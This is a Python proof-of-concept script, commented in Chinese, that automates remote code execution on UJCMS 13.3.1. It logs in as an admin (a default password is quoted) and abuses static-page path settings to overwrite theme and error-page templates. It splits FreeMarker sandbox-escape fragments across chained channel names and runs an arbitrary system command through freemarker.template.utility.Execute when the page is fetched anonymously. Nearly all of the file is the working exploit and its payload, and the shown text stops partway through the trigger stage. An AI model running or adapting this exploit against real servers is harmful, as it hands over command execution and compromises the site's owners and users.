#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
UJCMS 13.3.1 一键 RCE 复现脚本（站点级静态页路径缺失保留目录校验 -> 覆盖错误页模板 -> FreeMarker 沙箱逃逸）

漏洞链（3 个缺陷串联，无需模板编辑权限）：
  1) Site.Html.channel / article（站点级“栏目/文章静态页路径”）只做
     @Pattern("^(?!.*\\.\\.)[\\w-{}/]*$") 校验，没有 StaticPathGuard 的保留目录检查
     （StaticPathGuard 只校验栏目/文章级自定义路径）。具 siteSettings:html:update 权限的
     管理员经 PUT /api/backend/core/site-settings/html 可把静态页写进任意主题目录，
     包括覆盖正在使用的模板文件 /themes/<siteId>/<theme>/templates/index.html，
     或写入错误页视图 /themes/error/500.html（DefaultErrorViewResolver 的 500 视图）。
  2) 默认主题 channel.html 的 JSON-LD 面包屑宏把 channel.paths 中每个栏目名经
     ?json_string 原样输出在 [#noescape] 内（?json_string 不转义 [ ] $ { } = '）。
     栏目名的 @Length(max=50) 限制被“多级栏目链”拆分绕过：每个栏目名放一个 <=50 字符的
     FreeMarker 片段，深层栏目的页面渲染后即成为一份可执行的 500 错误页模板。
  3) 匿名访问被污染模板触发 TemplateException 后，Tomcat 错误分派的运行期请求属性
     jakarta.servlet.error.exception 经 HardenedFreeMarkerView.RequestScopesHashModel 的
     “请求属性回退”暴露给模板（.data_model['jakarta.servlet.error.exception']）；
     异常的 getEnvironment() -> Environment.getObjectWrapper() -> BeansWrapper.staticModels
     未在 SecureMemberAccessPolicy / TemplateMemberAccessPolicy 黑名单内，
     可取得 TemplateClassResolver.UNRESTRICTED_RESOLVER 并调用 Configuration
     .setNewBuiltinClassResolver(...)，随后 ?new() 构造
     freemarker.template.utility.Execute 执行任意系统命令（Runtime.exec）。
     模板末尾再把 resolver 恢复为 ALLOWS_NOTHING_RESOLVER，不残留 JVM 级弱化配置。

前置条件（脚本自动检查，不满足会中止并说明）：
  - 后台控制台账号（默认 admin / Ujcms@2026），具备 * 或对应权限
  - 站点 subDir 为空、未开启多域名（multiDomain=false）
  - 默认本地存储：htmlStorage path="" / templateStorage path="/themes"
  - 主题模板 templates/index.html 存在且可经模板文件接口读取

副作用与自动恢复：
  运行会临时修改站点静态化配置、创建若干栏目（含触发栏目），并在验证后自动恢复：
  1) 删除所有临时栏目（连带删除其生成的 /themes/error/*.html 及被覆盖的模板文件）
  2) 用原始内容恢复 templates/index.html
  3) 恢复站点静态化配置（原状态开启静态化时重新生成全站静态页）
  如中途异常，备份保存在 --backup-file，可手工恢复。

用法：
  python ujcms_rce_poc.py --url http://192.168.21.12:18088 --user admin --password Ujcms@2026 --cmd whoami
  可选：--no-restore  保留现场不恢复（再次运行前需先手动恢复模板）
        --force       忽略“植入页含预期外 FreeMarker 语法”的保护性中止
        --verbose     打印完整步骤日志（默认只打印最终结果一行）
  --cmd 限制：不能包含单引号 '、双引号 "、反斜杠 \\ 以及 </ 序列（会破坏模板中的单引号字符串/JSON 转义）。
"""

import argparse
import base64
import json
import os
import re
import secrets
import sys
import time
import warnings

warnings.filterwarnings("ignore")

try:
    sys.stdout.reconfigure(errors="replace")
except Exception:  # noqa: BLE001
    pass

try:
    import requests
except ImportError:
    print("需要 requests 库: pip install requests")
    sys.exit(1)

# ---------------------------------------------------------------------------
# 纯 Python SM3 + SM2（sm2p256v1）加密，兼容 BouncyCastle SM2Engine(Mode.C1C3C2)
# 服务端 Secures.sm2Decrypt 用 BC 解密：密文 = 0x04||C1x||C1y||C3||C2 的 Base64
# ---------------------------------------------------------------------------
_SM2_P = 0xFFFFFFFEFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFF00000000FFFFFFFFFFFFFFFF
_SM2_A = 0xFFFFFFFEFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFF00000000FFFFFFFFFFFFFFFC
_SM2_B = 0x28E9FA9E9D9F5E344D5A9E4BCF6509A7F39789F515AB8F92DDBCBD414D940E93
_SM2_N = 0xFFFFFFFEFFFFFFFFFFFFFFFFFFFFFFFF7203DF6B21C6052B53BBF40939D54123
_SM2_GX = 0x32C4AE2C1F1981195F9904466A39C9948FE30BBFF2660BE1715A4589334C74C7
_SM2_GY = 0xBC3736A2F4F6779C59BDCEE36B692153D0A9877CC62A474002DF32E52139F0A0

_SM3_IV = [0x7380166F, 0x4914B2B9, 0x172442D7, 0xDA8A0600,
           0xA96F30BC, 0x163138AA, 0xE38DEE4D, 0xB0FB0E4E]


def _rotl(x, n):
    n %= 32
    return ((x << n) | (x >> (32 - n))) & 0xFFFFFFFF


def _sm3_p0(x):
    return x ^ _rotl(x, 9) ^ _rotl(x, 17)


def _sm3_p1(x):
    return x ^ _rotl(x, 15) ^ _rotl(x, 23)


def sm3(data: bytes) -> bytes:
    ml = len(data) * 8
    data = data + b"\x80"
    data += b"\x00" * ((56 - len(data) % 64) % 64)
    data += ml.to_bytes(8, "big")
    v = _SM3_IV[:]
    for off in range(0, len(data), 64):
        w = [int.from_bytes(data[off + i * 4: off + i * 4 + 4], "big") for i in range(16)]
        for j in range(16, 68):
            w.append(_sm3_p1(w[j - 16] ^ w[j - 9] ^ _rotl(w[j - 3], 15)) ^ _rotl(w[j - 13], 7) ^ w[j - 6])
        w1 = [w[j] ^ w[j + 4] for j in range(64)]
        a, b, c, d, e, f, g, h = v
        for j in range(64):
            tj = 0x79CC4519 if j < 16 else 0x7A879D8A
            ss1 = _rotl(((_rotl(a, 12) + e + _rotl(tj, j)) & 0xFFFFFFFF), 7)
            ss2 = ss1 ^ _rotl(a, 12)
            if j < 16:
                ff = a ^ b ^ c
                gg = e ^ f ^ g
            else:
                ff = (a & b) | (a & c) | (b & c)
                gg = (e & f) | ((~e & 0xFFFFFFFF) & g)
            tt1 = (ff + d + ss2 + w1[j]) & 0xFFFFFFFF
            tt2 = (gg + h + ss1 + w[j]) & 0xFFFFFFFF
            d = c
            c = _rotl(b, 9)
            b = a
            a = tt1
            h = g
            g = _rotl(f, 19)
            f = e
            e = _sm3_p0(tt2)
        v = [x ^ y for x, y in zip(v, [a, b, c, d, e, f, g, h])]
    return b"".join(x.to_bytes(4, "big") for x in v)


def _ec_add(p1, p2):
    if p1 is None:
        return p2
    if p2 is None:
        return p1
    x1, y1 = p1
    x2, y2 = p2
    if x1 == x2 and (y1 + y2) % _SM2_P == 0:
        return None
    if p1 == p2:
        lam = (3 * x1 * x1 + _SM2_A) * pow(2 * y1, _SM2_P - 2, _SM2_P) % _SM2_P
    else:
        lam = (y2 - y1) * pow(x2 - x1, _SM2_P - 2, _SM2_P) % _SM2_P
    x3 = (lam * lam - x1 - x2) % _SM2_P
    y3 = (lam * (x1 - x3) - y1) % _SM2_P
    return (x3, y3)


def _ec_mul(k, point):
    r = None
    addend = point
    while k:
        if k & 1:
            r = _ec_add(r, addend)
        addend = _ec_add(addend, addend)
        k >>= 1
    return r


def _sm2_kdf(z: bytes, klen: int) -> bytes:
    out = b""
    ct = 1
    while len(out) < klen:
        out += sm3(z + ct.to_bytes(4, "big"))
        ct += 1
    return out[:klen]


def sm2_encrypt(data: bytes, pub_hex: str) -> str:
    pub = bytes.fromhex(pub_hex.strip())
    if len(pub) == 64:
        pub = b"\x04" + pub
    if len(pub) != 65 or pub[0] != 4:
        raise ValueError("客户端公钥格式不是 04||X||Y（130 位十六进制）")
    qx = int.from_bytes(pub[1:33], "big")
    qy = int.from_bytes(pub[33:65], "big")
    if (qy * qy - (qx * qx * qx + _SM2_A * qx + _SM2_B)) % _SM2_P != 0:
        raise ValueError("客户端公钥不在 sm2p256v1 曲线上")
    q = (qx, qy)
    while True:
        k = secrets.randbelow(_SM2_N - 1) + 1
        c1 = _ec_mul(k, (_SM2_GX, _SM2_GY))
        s = _ec_mul(k, q)
        x2 = s[0].to_bytes(32, "big")
        y2 = s[1].to_bytes(32, "big")
        t = _sm2_kdf(x2 + y2, len(data))
        if len(data) > 0 and not any(t):
            continue
        c2 = bytes(a ^ b for a, b in zip(data, t))
        c3 = sm3(x2 + data + y2)
        out = b"\x04" + c1[0].to_bytes(32, "big") + c1[1].to_bytes(32, "big") + c3 + c2
        return base64.b64encode(out).decode("ascii")


# ---------------------------------------------------------------------------
# 模板片段（每个 <= 50 字符 = channel.name 的 @Length(max=50) 上限）
# 每个片段作为一级栏目名称，按 根->叶 顺序进入 channel.paths 的 JSON-LD。
# ---------------------------------------------------------------------------
PREFIX_FRAGS = [
    "[#assign k='jakarta.servlet.error.exception']",   # 1 错误分派请求属性名
    "[#assign e=.data_model[k]]",                      # 2 经 RequestScopesHashModel 回退取请求属性
    "[#assign v=e.environment!e.cause.environment]",   # 3 ServletException.cause=TemplateException
    "[#assign c=v.configuration]",                     # 4 Configuration
    "[#assign w=v.objectWrapper]",                     # 5 Java8ObjectWrapper
    "[#assign m=w.staticModels]",                      # 6 BeansWrapper.staticModels
    "[#assign op=w.memberAccessPolicy]",                # 7 保存原始成员策略（执行完恢复）
    # 关键点：UJCMS 的 TemplateMemberAccessPolicy.isToStringAlwaysExposed() 返回 false，
    # FreeMarker 2.3.35 在 staticModels 里内省“接口”类型（TemplateClassResolver 是接口）时
    # 会抛 BugException("toString() method not found")。先把包装器的成员策略换成 FreeMarker
    # 自带的 DefaultMemberAccessPolicy（isToStringAlwaysExposed 为 true），接口内省才成功。
    "[#assign a='freemarker.ext.beans.']",             # 7
    "[#assign b='DefaultMemberAccessPolicy']",         # 8
    "[#assign dc=m[a+b]]",                             # 9
    "[#assign vi=c.incompatibleImprovements]",         # 10
    "[#assign pol=dc.getInstance(vi)]",                # 11
    "[#assign z0=w.setMemberAccessPolicy(pol)]",       # 12 替换成员策略
    "[#assign m=w.staticModels]",                      # 13 重新取静态模型
    "[#assign a='freemarker.core.']",                  # 14
    "[#assign b='TemplateClassResolver']",             # 15
    "[#assign r=m[a+b]]",                              # 16 freemarker.core.TemplateClassResolver
    "[#assign u=r.UNRESTRICTED_RESOLVER]",             # 17 ?new 放开
    "[#assign z=c.setNewBuiltinClassResolver(u)]",     # 18 Configuration 单例改写（JVM 级）
    "[#assign n='freemarker.template.utility.Execute']",  # 19
    "[#assign ox=n?new()]",                            # 20 Execute 实例（执行后输出 stdout）
]
EXEC_FRAG = "${ox(q)}"
RESTORE_FRAGS = [
    "[#assign u2=r.ALLOWS_NOTHING_RESOLVER]",          # 执行后把 resolver 恢复为 ALLOWS_NOTHING
    "[#assign z2=c.setNewBuiltinClassResolver(u2)]",
    "[#assign z3=w.setMemberAccessPolicy(op)]",         # 恢复原始成员策略
]
MAX_NAME_LEN = 50


def build_fragments(cmd: str):
    """返回 (frags, exec_pos)，exec_pos 为 ${ox(q)} 片段在 frags 中的 1-based 序号。"""
    if not cmd:
        raise ValueError("--cmd 不能为空")
    for ch, why in (("'", "单引号"), ('"', "双引号"), ("\\", "反斜杠"), ("\n", "换行"), ("\r", "回车")):
        if ch in cmd:
            raise ValueError("--cmd 不能包含%s（%r）：会破坏模板里的 FT L 字符串" % (why, ch))
    if "</" in cmd:
        raise ValueError("--cmd 不能包含 '</'：?json_string 会把 </ 转义成 <\\/，导致命令失真")
    if any(ord(c) > 126 for c in cmd):
        raise ValueError("--cmd 仅支持可打印 ASCII 字符")

    # q 片段：[#assign q='<chunk>']（首个 chunk<=36，后续 q+'<chunk>' <=34）
    q_frags = []
    if len(cmd) <= 36:
        q_frags.append("[#assign q='%s']" % cmd)
    else:
        first, rest = cmd[:36], cmd[36:]
        q_frags.append("[#assign q='%s']" % first)
        while rest:
            chunk, rest = rest[:34], rest[34:]
            q_frags.append("[#assign q=q+'%s']" % chunk)

    # 片段顺序：前缀 -> q 赋值 -> 执行；执行之后紧跟“恢复 resolver”片段（放在后面的栏目名里，
    # 同一页面按 paths 顺序依次执行）。leaf（最后一个片段）的栏目名是恢复动作。
    frags = PREFIX_FRAGS + q_frags + [EXEC_FRAG] + RESTORE_FRAGS
    for i, f in enumerate(frags):
        if len(f) > MAX_NAME_LEN:
            raise AssertionError("片段 %d 超过 %d 字符(%d): %r" % (i + 1, MAX_NAME_LEN, len(f), f))
        if "\x00" in f:
            raise AssertionError("片段含 NUL")
    exec_pos = len(PREFIX_FRAGS) + len(q_frags) + 1  # 1-based
    return frags, exec_pos


# ---------------------------------------------------------------------------
# HTTP 客户端
# ---------------------------------------------------------------------------
BROWSER_UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
              "(KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36")
ANON_HEADERS = {
    "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
    "Accept-Language": "zh-CN,zh;q=0.9,en;q=0.8",
    "User-Agent": BROWSER_UA,
}
CONSOLE_HEADER = "X-Ujcms-Console"
SITE_HEADER = "ujcms-site-id"


class PocError(Exception):
    def __init__(self, message, status=None, body=None):
        super().__init__(message)
        self.status = status
        self.body = body


class Poc:
    def __init__(self, args):
        self.args = args
        self.base = args.url.rstrip("/")
        self.s = requests.Session()
        self.site_id = None
        self.site = None
        self.theme = None
        self.orig_html = None
        self.tpl_id = None
        self.tpl_parent = None
        self.tpl_idx_path = None
        self.orig_tpl_text = None
        self.orig_err_text = None
        self.leaf_slug = None
        self.marker = "UJCMS-POC-" + secrets.token_hex(3).upper()
        self.prefix = "poc" + secrets.token_hex(2)
        self.chain_ids = []
        self.chain_root_id = None
        self.trigger_ids = []
        self.channel_model_id = None
        self.article_model_id = None
        self.frags, self.exec_pos = build_fragments(args.cmd)
        self.mutated = False
        self.error = None

    # ---------------- 基础 HTTP ----------------
    def headers(self, json_body=False):
        h = {CONSOLE_HEADER: "1", "Accept": "application/json, text/plain, */*",
             "User-Agent": BROWSER_UA}
        if self.site_id is not None:
            h[SITE_HEADER] = str(self.site_id)
        if json_body:
            h["Content-Type"] = "application/json"
        return h

    def raw(self, method, path, params=None, body=None, timeout=40, anonymous=False):
        url = self.base + path
        try:
            if anonymous:
                return requests.request(method, url, params=params, json=body,
                                        headers=ANON_HEADERS, timeout=timeout,
                                        allow_redirects=False)
            return self.s.request(method, url, params=params, json=body,
                                  headers=self.headers(body is not None), timeout=timeout)
        except requests.RequestException as e:
            raise PocError("请求 %s %s 失败: %s" % (method, path, e))

    def api(self, method, path, params=None, body=None, timeout=40, ok_body_snippet=600):
        r = self.raw(method, path, params=params, body=body, timeout=timeout)
        if r.status_code not in (200, 201, 204):
            raise PocError("%s %s 返回 HTTP %d: %s" % (method, path, r.status_code, r.text[:ok_body_snippet]),
                           status=r.status_code, body=r.text[:2000])
        try:
            data = r.json()
        except ValueError:
            raise PocError("%s %s 返回非 JSON: %s" % (method, path, r.text[:ok_body_snippet]),
                           status=r.status_code, body=r.text[:2000])
        if isinstance(data, dict) and "status" in data and data.get("status") not in (0, None):
            raise PocError("%s %s 业务失败 status=%s: %s" % (method, path, data.get("status"), data),
                           status=r.status_code, body=r.text[:2000])
        return data

    # ---------------- 登录 ----------------
    def login(self):
        r = self.raw("GET", "/api/env/client-public-key")
        if r.status_code != 200:
            raise PocError("获取客户端 SM2 公钥失败 HTTP %d: %s" % (r.status_code, r.text[:200]))
        pub = r.text.strip()
        if not re.fullmatch(r"(04)?[0-9a-fA-F]{128}", pub):
            raise PocError("客户端公钥格式异常: %r" % pub[:80])
        enc = sm2_encrypt(self.args.password.encode("utf-8"), pub)
        body = {"username": self.args.user, "password": enc}
        r = self.s.post(self.base + "/api/auth/console/login", json=body,
                        headers={CONSOLE_HEADER: "1", "Accept": "application/json, */*",
                                 "User-Agent": BROWSER_UA},
                        timeout=30)
        try:
            data = r.json()
        except ValueError:
            raise PocError("登录返回非 JSON (HTTP %d): %s" % (r.status_code, r.text[:300]))
        if r.status_code != 200 or data.get("status") != 0:
            raise PocError("控制台登录失败 (HTTP %d): %s" % (r.status_code, json.dumps(data, ensure_ascii=False)[:500]))
        # 验证会话可用
        site = self.api("GET", "/api/backend/core/site/current")
        if not isinstance(site, dict) or not site.get("id"):
            raise PocError("登录后读取当前站点失败: %s" % str(site)[:300])
        self.site = site
        self.site_id = int(site["id"])

    # ---------------- 环境检查 / 信息收集 ----------------
    def bootstrap(self):
        site = self.site
        theme = site.get("theme") or "default"
        sub_dir = site.get("subDir") or ""
        if sub_dir:
            raise PocError("站点启用了子目录(subDir=%r)，本脚本只支持根站点" % sub_dir)
        self.theme = theme
        print("  [+] 当前站点: id=%s name=%s theme=%s" % (self.site_id, site.get("name"), theme))

        # 原始静态化配置
        html_cfg = self.api("GET", "/api/backend/core/site-settings/html")
        if not isinstance(html_cfg, dict):
            raise PocError("读取静态化配置失败: %s" % str(html_cfg)[:300])
        self.orig_html = {
            "enabled": bool(html_cfg.get("enabled", False)),
            "auto": bool(html_cfg.get("auto", True)),
            "listPages": int(html_cfg.get("listPages", 1)),
            "channel": html_cfg.get("channel") or "/channels/{channel_slug}/index",
            "article": html_cfg.get("article") or "/articles/{article_id}",
        }
        print("  [+] 原始静态化配置: " + json.dumps(self.orig_html, ensure_ascii=False))

        # 全局配置：多域名 / 存储点
        try:
            cfg = self.api("GET", "/api/backend/core/config")
        except PocError as e:
            cfg = None
            print("  [!] 读取全局配置失败(跳过存储/多域名检查): %s" % e)
        if isinstance(cfg, dict):
            if cfg.get("multiDomain") is True:
                raise PocError("全局开启了多域名(multiDomain=true)，静态路径会带域名前缀，本脚本不支持")
            hs = cfg.get("htmlStorage") or {}
            ts = cfg.get("templateStorage") or {}
            if int(hs.get("type", 0) or 0) != 0 or (hs.get("path") or "") not in ("", None):
                raise PocError("htmlStorage 不是默认本地配置(type=%r,path=%r)，脚本不支持"
                               % (hs.get("type"), hs.get("path")))
            if int(ts.get("type", 0) or 0) != 0 or (ts.get("path") or "/themes").rstrip("/") != "/themes":
                raise PocError("templateStorage 不是默认 /themes(type=%r,path=%r)，脚本不支持"
                               % (ts.get("type"), ts.get("path")))
            print("  [+] 存储检查通过: htmlStorage 本地根目录, templateStorage=/themes")

        # 栏目列表：取模型 ID、检查 slug 占用
        channels = self.api("GET", "/api/backend/core/channel", params={"isIncludeChildren": "true"})
        if not isinstance(channels, list):
            raise PocError("读取栏目列表失败: %s" % str(channels)[:300])
        for c in channels:
            cm, am = c.get("channelModelId"), c.get("articleModelId")
            if cm and am and int(cm) > 0 and int(am) > 0:
                self.channel_model_id, self.article_model_id = int(cm), int(am)
                break
        if not self.channel_model_id:
            raise PocError("未能从现有栏目获取 channelModelId/articleModelId（站点没有任何栏目？）")
        existing = {str(c.get("slug") or "").lower() for c in channels}
        if "500" not in existing:
            self.leaf_slug = "500"
        elif "5xx" not in existing:
            self.leaf_slug = "5xx"
        else:
            raise PocError("已存在 slug=500/5xx 的栏目，无法写入 /themes/error/500.html 或 5xx.html")
        print("  [+] 栏目模型 ID: channel=%d article=%d；错误页载体 slug=%s（现有栏目 %d 个）"
              % (self.channel_model_id, self.article_model_id, self.leaf_slug, len(channels)))

        # 模板文件备份（经模板文件接口读取原文）
        self.tpl_id = "/%d/%s/templates/index.html" % (self.site_id, theme)
        self.tpl_parent = "/%d/%s/templates" % (self.site_id, theme)
        self.tpl_idx_path = "/themes/%d/%s/templates/index" % (self.site_id, theme)
        try:
            self.orig_tpl_text = self.read_template(self.tpl_id)
        except PocError as e:
            raise PocError("读取模板 %s 失败（需要 webFileTemplate:show 权限，且未关闭文件管理）: %s" % (self.tpl_id, e))
        if self.orig_tpl_text is None:
            raise PocError("无法读取模板 %s 的原文（模板不存在或文件管理未开启），为避免无法恢复而中止"
                           % self.tpl_id)
        if "${noSuchVar}" in self.orig_tpl_text:
            raise PocError("模板 %s 已处于被污染状态（含 ${noSuchVar}），请先恢复原模板后再运行" % self.tpl_id)
        # /themes/error/<500|5xx>.html 若原本存在（自定义错误页），先备份、恢复时放回
        self.orig_err_text = self.read_template("/error/%s.html" % self.leaf_slug)
        if self.orig_err_text is not None:
            print("  [!] /themes/error/%s.html 原本存在，已备份，恢复时会写回" % self.leaf_slug)
        print("  [+] 已备份模板原文 templates/index.html (%d 字节)" % len(self.orig_tpl_text))

        # 首页当前应可正常访问（200）
        r = self.raw("GET", "/", anonymous=True)
        if r.status_code != 200 or not r.text.strip():
            raise PocError("运行前匿名访问首页返回 HTTP %d，站点状态不正常，先修复再运行" % r.status_code)
        print("  [+] 匿名访问首页 HTTP 200（%d 字节）" % len(r.content))

        # 保存备份文件
        self.save_backup()

    def read_template(self, file_id):
        r = self.raw("GET", "/api/backend/ext/web-file-template/show", params={"id": file_id})
        if r.status_code == 404:
            return None
        if r.status_code != 200:
            raise PocError("GET show?id=%s 返回 HTTP %d: %s" % (file_id, r.status_code, r.text[:300]),
                           status=r.status_code)
        text = (r.text or "").strip()
        if not text or text == "null":
            # 控制器返回 null（文件不存在）时 Spring 不回响应体
            return None
        try:
            d = json.loads(text)
        except ValueError:
            raise PocError("GET show?id=%s 返回非 JSON: %s" % (file_id, text[:300]), status=r.status_code)
        if isinstance(d, dict) and d.get("text") is not None:
            return d["text"]
        return None

    def save_backup(self):
        try:
            data = {
                "url": self.base,
                "site_id": self.site_id,
                "theme": self.theme,
                "tpl_id": self.tpl_id,
                "leaf_slug": self.leaf_slug,
                "orig_html": self.orig_html,
                "orig_template_text": self.orig_tpl_text,
                "orig_error_file_text": self.orig_err_text,
                "created": time.strftime("%Y-%m-%d %H:%M:%S"),
            }
            with open(self.args.backup_file, "w", encoding="utf-8") as f:
                json.dump(data, f, ensure_ascii=False, indent=2)
            print("  [+] 备份已保存: %s" % os.path.abspath(self.args.backup_file))
        except OSError as e:
            raise PocError("写备份文件失败(%s)，为避免无法恢复而中止: %s" % (self.args.backup_file, e))

    # ---------------- 业务操作 ----------------
    def set_html(self, enabled, channel=None, auto=None, list_pages=None, article=None):
        body = {
            "enabled": bool(enabled),
            "auto": bool(self.orig_html["auto"] if auto is None else auto),
            "listPages": int(self.orig_html["listPages"] if list_pages is None else list_pages),
            "channel": self.orig_html["channel"] if channel is None else channel,
            "article": self.orig_html["article"] if article is None else article,
        }
        self.api("PUT", "/api/backend/core/site-settings/html", body=body)
        return body

    def channel_id_by_slug(self, slug, parent_id):
        for params in ({"isIncludeChildren": "true"},
                       {"isIncludeChildren": "false", "parentId": parent_id} if parent_id is not None
                       else {"isIncludeChildren": "false"}):
            chans = self.api("GET", "/api/backend/core/channel", params=params)
            if isinstance(chans, list):
                for c in chans:
                    if c.get("slug") == slug:
                        return int(c["id"])
        raise PocError("新建栏目后未找到 slug=%s 的栏目" % slug)

    def create_channel(self, name, slug, parent_id, seo_title=None):
        body = {
            "channelModelId": self.channel_model_id,
            "articleModelId": self.article_model_id,
            "name": name,
            "slug": slug,
            "parentId": parent_id,
            "type": 1,
            "nav": False,
        }
        if seo_title is not None:
            body["seoTitle"] = seo_title
        self.api("POST", "/api/backend/core/channel", body=body)
        return self.channel_id_by_slug(slug, parent_id)

    def list_tasks(self):
        try:
            d = self.api("GET", "/api/backend/core/task",
                         params={"page": 1, "pageSize": 100, "Q_OrderBy": "id_desc"})
        except PocError:
            d = self.api("GET", "/api/backend/core/task", params={"page": 1, "pageSize": 100})
        if isinstance(d, dict):
            content = d.get("content")
            if isinstance(content, list):
                return content
        if isinstance(d, list):
            return d
        return []

    def max_task_id(self):
        try:
            return max([int(t.get("id", 0) or 0) for t in self.list_tasks()] or [0])
        except PocError:
            return 0

    def wait_tasks(self, after_id, timeout=90, label=""):
        """等待 id>after_id 的任务全部结束（成功任务会被删除，出错任务保留 status=2）。"""
        deadline = time.time() + timeout
        tasks = []
        while True:
            try:
                tasks = [t for t in self.list_tasks() if int(t.get("id", 0) or 0) > after_id]
            except PocError:
                tasks = []
            pending = [t for t in tasks if t.get("status") in (0, 1)]
            if not pending:
                return tasks
            if time.time() > deadline:
                raise PocError("等待生成任务超时(%ss)%s，仍在运行: %s"
                               % (timeout, label, [(t.get("id"), t.get("status")) for t in pending]))
            time.sleep(0.5)

    # ---------------- 阶段 A：把错误页模板植入 /themes/error/500.html ----------------
    def check_planted(self, text):
        if not text:
            raise PocError("植入的错误页文件为空")
        rest = text
        for i, f in enumerate(self.frags):
            pos = rest.find(f)
            if pos < 0:
                raise PocError("植入的错误页中缺少第 %d 个片段 %r（文件 %d 字符）。"
                               "请确认站点 GEO 设置 JSON-LD 开关(site.geo.jsonLdEnabled)开启、"
                               "且主题 channel 模板未被定制去掉了 breadcrumbJsonLd"
                               % (i + 1, f, len(text)))
            rest = rest[:pos] + rest[pos + len(f):]
        suspicious = {}
        for tok in ("[#", "[@", "${"):
            n = rest.count(tok)
            if n:
                suspicious[tok] = n
        if suspicious:
            idx = min([rest.find(t) for t in suspicious if rest.find(t) >= 0])
            snippet = rest[max(0, idx - 60): idx + 120].replace("\r", " ").replace("\n", " ")
            msg = ("植入的错误页里还有预期之外的 FreeMarker 标记 %s（主题把栏目名又输出了一遍？）。"
                   "二次解析可能失败。上下文: ...%s..." % (suspicious, snippet))
            if not self.args.force:
                raise PocError(msg + "（确认安全后可加 --force 跳过此检查）")
            print("  [!] %s" % msg)

    def plant_error_template(self):
        print("[*] 阶段 A：写入 500 错误页模板 /themes/error/%s.html" % self.leaf_slug)
        self.mutated = True
        # 1) 关闭静态化并清掉可能存在的旧静态首页
        self.set_html(False, self.orig_html["channel"], auto=True)
        self.api("POST", "/api/backend/core/generator/html-home")
        print("  [+] 已关闭静态化并清理旧静态首页")

        # 2) 创建栏目链（此时静态化关闭，不触发任何生成任务）
        print("  [*] 创建 %d 级栏目链（每个栏目名 = 一个 <=50 字符的模板片段）..." % len(self.frags))
        parent = None
        ids = []
        for i, frag in enumerate(self.frags):
            is_leaf = (i == len(self.frags) - 1)
            slug = self.leaf_slug if is_leaf else "%s-%02d" % (self.prefix, i)
            cid = self.create_channel(frag, slug, parent, self.marker if is_leaf else None)
            ids.append(cid)
            parent = cid
        self.chain_ids = ids
        self.chain_root_id = ids[0]
        print("  [+] 栏目链已创建: %s ... %s (leaf=%s, seoTitle=%s)"
              % (ids[0], ids[-1], self.leaf_slug, self.marker))

        # 3) 打开静态化，栏目路径指向 /themes/error/{channel_slug}，用 nav 更新触发生成
        self.set_html(True, "/themes/error/{channel_slug}", auto=True)
        before = self.max_task_id()
        self.api("PUT", "/api/backend/core/channel/nav", body={"id": ids[-1], "nav": False})
        tasks = self.wait_tasks(before, timeout=120, label=" (阶段A 栏目页生成)")
        errs = [t for t in tasks if t.get("status") == 2]
        if errs:
            info = (errs[0].get("errorInfo") or "")
            raise PocError("栏目静态页生成任务失败: " + info[:1000])

        # 4) 校验植入文件
        doc = self.api("GET", "/api/backend/ext/web-file-template/show",
                       params={"id": "/error/%s.html" % self.leaf_slug})
        text = (doc or {}).get("text") if isinstance(doc, dict) else None
        if text is None:
            raise PocError("未找到生成的 /themes/error/%s.html（静态页未写入默认存储？）" % self.leaf_slug)
        self.check_planted(text)
        print("  [+] 错误页模板已植入 /themes/error/%s.html（%d 字符，含全部 %d 个片段）"
              % (self.leaf_slug, len(text), len(self.frags)))

    # ---------------- 阶段 B：覆盖首页模板并触发 ----------------
    def trigger(self):
        print("[*] 阶段 B：覆盖首页模板并触发模板异常")
        # 1) 关静态化并删除阶段 A 任务生成的静态首页 /index.html
        self.set_html(False, "/themes/error/{channel_slug}", auto=True)
        self.api("POST", "/api/backend/core/generator/html-home")
        print("  [+] 已删除静态首页文件 /index.html（避免目录重定向命中旧静态页）")

        # 2) 等待 FreeMarker 模板缓存（默认 updateDelay=5s）过期
        print("  [*] 等待 FreeMarker 模板缓存刷新窗口 6.5s ...")
        time.sleep(6.5)

        for attempt in (1, 2, 3):
            print("  [*] 第 %d 次尝试：静态页栏目路径 -> %s，创建触发栏目 name=${noSuchVar}" % (attempt, self.tpl_idx_path))
            self.set_html(True, self.tpl_idx_path, auto=True)
            before = self.max_task_id()
            trig_slug = "%s-trig%d" % (self.prefix, attempt)
            cid = self.create_channel("${noSuchVar}", trig_slug, None, None)
            self.trigger_ids.append(cid)
            tasks = self.wait_tasks(before, timeout=120, label=" (阶段B 触发任务)")
            errs = [t for t in tasks if t.get("status") == 2]
            expect_errs = [t for t in errs
                           if "InvalidReferenceException" in (t.get("errorInfo") or "")
                           or "noSuchVar" in (t.get("errorInfo") or "")]
            other_errs = [t for t in errs if t not in expect_errs]

            # 模板文件此刻应已被覆盖为触发栏目的渲染页
            doc = self.api("GET", "/api/backend/ext/web-file-template/show", params={"id": self.tpl_id})
            ttext = (doc or {}).get("text") if isinstance(doc, dict) else None
            if ttext is None or "${noSuchVar}" not in ttext:
                raise PocError("templates/index.html 未被覆盖为含 ${noSuchVar} 的页面（触发栏目生成未执行？）")

            if expect_errs:
                print("  [+] 触发成功：updateHomeHtml 渲染被污染的模板抛出模板异常（InvalidReferenceException）")
                break
            if other_errs:
                raise PocError("生成任务以非预期错误结束: " + (other_errs[0].get("errorInfo") or "")[:1000])
            # 没有错误任务：命中了 FreeMarker 模板缓存（旧模板渲染成功，写出了静态首页）→ 清理后重试
            print("  [!] 本次未触发模板异常（可能命中 FreeMarker 模板缓存），清理静态首页后重试")
            self.set_html(False, self.tpl_idx_path, auto=True)
            self.api("POST", "/api/backend/core/generator/html-home")
            time.sleep(6.5)
        else:
            raise PocError("3 次尝试后仍未触发模板异常（模板缓存未刷新？检查 spring.freemarker 缓存配置）")

        # 3) 匿名触发首页：带浏览器 Accept: text/html 才会走 BasicErrorController.errorHtml
        print("  [*] 匿名 GET / 触发（Accept: text/html）...")
        last_status, last_text = None, ""
        for _ in range(5):
            r = self.raw("GET", "/", anonymous=True)
            last_status, last_text = r.status_code, r.text
            if r.status_code == 500 and self.marker in r.text and "[#assign k=" not in r.text:
                if "${ox(q)}" in r.text:
                    # 错误页模板被渲染了，但执行片段没有生效（可能命令执行失败）
                    break
